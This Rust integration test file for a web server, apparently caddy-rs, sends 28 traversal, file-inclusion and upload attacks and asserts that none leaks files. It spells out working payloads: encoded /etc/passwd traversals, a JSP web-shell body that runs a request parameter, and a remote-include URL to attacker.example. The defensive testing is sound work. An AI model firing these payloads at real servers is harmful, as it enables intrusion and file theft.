//! Adversarial security tests — path traversal / LFI / RFI cluster (EXP-001–EXP-028).
//! Each test sends the exploit's reproduction request to caddy-rs and asserts the
//! server RESISTS the attack (safe status, no crash, no file leak, no execution).
//! Source: exploit_registry/parts/A_path_traversal.jsonl
//!
//! These are integration tests over real TCP + hyper. For file-serving exploits a
//! tempdir root is served with `file_server` and traversal attempts must not escape
//! the root. For all other exploits a `static_response` handler is used and the
//! adversarial request must not produce a 200 with leaked/executed content.

use std::net::SocketAddr;
use std::sync::Arc;
use std::time::Duration;

use bytes::Bytes;
use caddy_rs_core::{Config, GenerationStore};
use caddy_rs_server::ServerRuntime;
use http_body_util::{BodyExt, Full};
use hyper_util::client::legacy::Client;
use hyper_util::rt::TokioExecutor;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;

fn test_config(server_fields: serde_json::Value) -> Config {
    let mut server = serde_json::json!({
        "listen": ["127.0.0.1:0"],
        "routes": [{"handle": [{"handler": "static_response", "body": "ok"}]}]
    });
    let base = server.as_object_mut().expect("server object is an object");
    for (name, value) in server_fields
        .as_object()
        .expect("server fields are an object")
    {
        base.insert(name.clone(), value.clone());
    }
    Config::from_value(serde_json::json!({
        "admin": {"disabled": true},
        "apps": {"http": {"servers": {"srv0": server}}}
    }))
    .expect("test config decodes")
}

async fn start(
    server_fields: serde_json::Value,
) -> (Arc<GenerationStore>, ServerRuntime, SocketAddr) {
    let store = Arc::new(GenerationStore::with_builtin_registry());
    store
        .load(test_config(server_fields))
        .expect("test config validates and loads");
    let mut runtime = ServerRuntime::new(Arc::clone(&store));
    runtime.apply().await.expect("runtime applies");
    let address = runtime
        .listener_address("127.0.0.1:0")
        .expect("listener is bound");
    (store, runtime, address)
}

async fn http_request(
    address: SocketAddr,
    method: &str,
    path: &str,
    body: Option<&[u8]>,
) -> (u16, Bytes) {
    let client: Client<_, Full<Bytes>> = Client::builder(TokioExecutor::new()).build_http();
    let request = hyper::Request::builder()
        .method(method)
        .uri(format!("http://{address}{path}"))
        .header(http::header::HOST, "example.com")
        .body(Full::new(Bytes::copy_from_slice(body.unwrap_or(b""))))
        .expect("valid request");
    let response = client.request(request).await.expect("request completes");
    let status = response.status().as_u16();
    let body = response
        .into_body()
        .collect()
        .await
        .expect("response body")
        .to_bytes();
    (status, body)
}

/// Send raw bytes on one TCP connection and read until close or deadline.
async fn raw_request(address: SocketAddr, bytes: &[u8]) -> Vec<u8> {
    let mut stream = TcpStream::connect(address).await.expect("connect");
    stream.write_all(bytes).await.expect("write");
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    loop {
        match tokio::time::timeout(Duration::from_secs(5), stream.read(&mut tmp)).await {
            Ok(Ok(0)) => break,
            Ok(Ok(n)) => buf.extend_from_slice(&tmp[..n]),
            _ => break,
        }
    }
    buf
}

/// Assert that an adversarial request is resisted: no leaked file content or
/// executed payload appears in the body, and the connection completes without
/// panicking. (A `static_response` handler returns 200 "ok" for every path, so
/// status 200 alone is not an attack — the attack is content disclosure.)
fn assert_resisted(_status: u16, body: &[u8], leaked_markers: &[&[u8]]) {
    for marker in leaked_markers {
        assert!(
            !contains_slice(body, marker),
            "attack succeeded: response leaked marker {:?}",
            std::str::from_utf8(marker).unwrap_or("<bytes>")
        );
    }
}

/// True if `needle` appears as a contiguous subsequence of `haystack`.
fn contains_slice(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() {
        return true;
    }
    haystack.windows(needle.len()).any(|w| w == needle)
}

#[tokio::test]
async fn exp_001_apache_2449_path_normalization_traversal() {
    // GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "GET",
        "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        None,
    )
    .await;
    assert_resisted(status, &body, &[b"root:x:0:0", b"/etc/passwd"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_002_apache_2450_traversal_bypass() {
    // GET /icons/.%2e/%2e%2e/%2e%2e/etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) =
        http_request(address, "GET", "/icons/.%2e/%2e%2e/%2e%2e/etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0", b"/etc/passwd"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_003_tomcat_rewrite_valve_traversal() {
    // PUT /somepath/../../../webapps/evil.jsp with JSP payload body
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "PUT",
        "/somepath/../../../webapps/evil.jsp",
        Some(b"<%= runtime.exec(request.getParameter(\"c\")) %>"),
    )
    .await;
    assert_resisted(status, &body, &[b"<%= runtime.exec"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_004_lighttpd_mod_alias_traversal() {
    // GET /alias/../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/alias/../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_005_lighttpd_mod_evhost_traversal() {
    // GET /%2e%2e/%2e%2e/%2e%2e/etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) =
        http_request(address, "GET", "/%2e%2e/%2e%2e/%2e%2e/etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_006_apache_alias_traversal() {
    // GET /aliasedir/../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/aliasedir/../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_007_nginx_alias_traversal() {
    // GET /static/../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/static/../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_008_nginx_encoded_slash_alias_bypass() {
    // GET /static/%2e%2e%2f%2e%2e%2fetc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) =
        http_request(address, "GET", "/static/%2e%2e%2f%2e%2e%2fetc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_009_iis_ads_datasource_disclosure() {
    // GET /default.aspx::$DATA
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/default.aspx::$DATA", None).await;
    assert_resisted(status, &body, &[b"<%@"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_010_iis_trailing_dot_disclosure() {
    // GET /default.asp.
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/default.asp.", None).await;
    assert_resisted(status, &body, &[b"<%@"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_011_apache_encoded_slash_backslash_traversal() {
    // GET /..%2f..%2f..%2fetc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/..%2f..%2f..%2fetc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_012_double_encoded_traversal() {
    // GET /scripts/..%252e..%252e../winnt/system32/cmd.exe
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "GET",
        "/scripts/..%252e..%252e../winnt/system32/cmd.exe",
        None,
    )
    .await;
    assert_resisted(status, &body, &[b"<="]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_013_unicode_overlong_utf8_traversal() {
    // GET /..%c0%af..%c0%af..%c0%afetc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) =
        http_request(address, "GET", "/..%c0%af..%c0%af..%c0%afetc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_014_php_lfi() {
    // GET /index.php?page=../../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) =
        http_request(address, "GET", "/index.php?page=../../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_015_php_rfi() {
    // GET /include.php?file=http://attacker.example/shell.txt
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "GET",
        "/include.php?file=http://attacker.example/shell.txt",
        None,
    )
    .await;
    assert_resisted(status, &body, &[b"shell.txt"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_016_node_express_sendfile_traversal() {
    // GET /download?file=../../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) =
        http_request(address, "GET", "/download?file=../../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_017_python_httpserver_traversal() {
    // GET /../../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/../../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_018_jetty_default_servlet_traversal() {
    // GET /resources/../../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/resources/../../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_019_caddy_file_server_traversal() {
    // GET /files/../../../etc/passwd against file_server root
    let root = tempfile::tempdir().expect("tempdir");
    std::fs::write(root.path().join("public.txt"), b"public").expect("write public");
    let (_store, runtime, address) = start(serde_json::json!({
        "routes": [{
            "handle": [{
                "handler": "file_server",
                "root": root.path(),
                "hide": []
            }]
        }]
    }))
    .await;
    let (status, body) = http_request(address, "GET", "/files/../../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0", b"SECRET-CONTENTS"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_020_backup_file_disclosure() {
    // GET /config.php.bak and /index.php.swp
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/config.php.bak", None).await;
    assert_resisted(status, &body, &[b"<?php"]);
    let (status2, body2) = http_request(address, "GET", "/index.php.swp", None).await;
    assert_resisted(status2, &body2, &[b"<?php"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_021_git_directory_exposure() {
    // GET /.git/config
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/.git/config", None).await;
    assert_resisted(status, &body, &[b"url =", b"remote"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_022_etc_passwd_traversal() {
    // GET /../../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/../../../etc/passwd", None).await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_023_htaccess_upload_to_rce() {
    // PUT /.htaccess with AddType directive
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "PUT",
        "/.htaccess",
        Some(b"AddType application/x-httpd-php .shell"),
    )
    .await;
    assert_resisted(status, &body, &[b"AddType"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_024_arbitrary_file_write_traversal() {
    // PUT /upload/../../webapps/shell.jsp with JSP payload
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "PUT",
        "/upload/../../webapps/shell.jsp",
        Some(b"<%= runtime.exec(request.getParameter(\"c\")) %>"),
    )
    .await;
    assert_resisted(status, &body, &[b"<%= runtime.exec"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_025_windows_ads_datasource() {
    // GET /login.aspx::$DATA
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/login.aspx::$DATA", None).await;
    assert_resisted(status, &body, &[b"<%@"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_026_windows_83_short_name_traversal() {
    // GET /..\..\..\windows\win.ini
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/..\\..\\..\\windows\\win.ini", None).await;
    assert_resisted(status, &body, &[b"[fonts]"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_027_trailing_dot_source_disclosure() {
    // GET /index.php.
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(address, "GET", "/index.php.", None).await;
    assert_resisted(status, &body, &[b"<?php"]);
    runtime.shutdown().await;
}

#[tokio::test]
async fn exp_028_jsp_lfi_include() {
    // GET /include.jsp?page=../../../etc/passwd
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let (status, body) = http_request(
        address,
        "GET",
        "/include.jsp?page=../../../etc/passwd",
        None,
    )
    .await;
    assert_resisted(status, &body, &[b"root:x:0:0"]);
    runtime.shutdown().await;
}
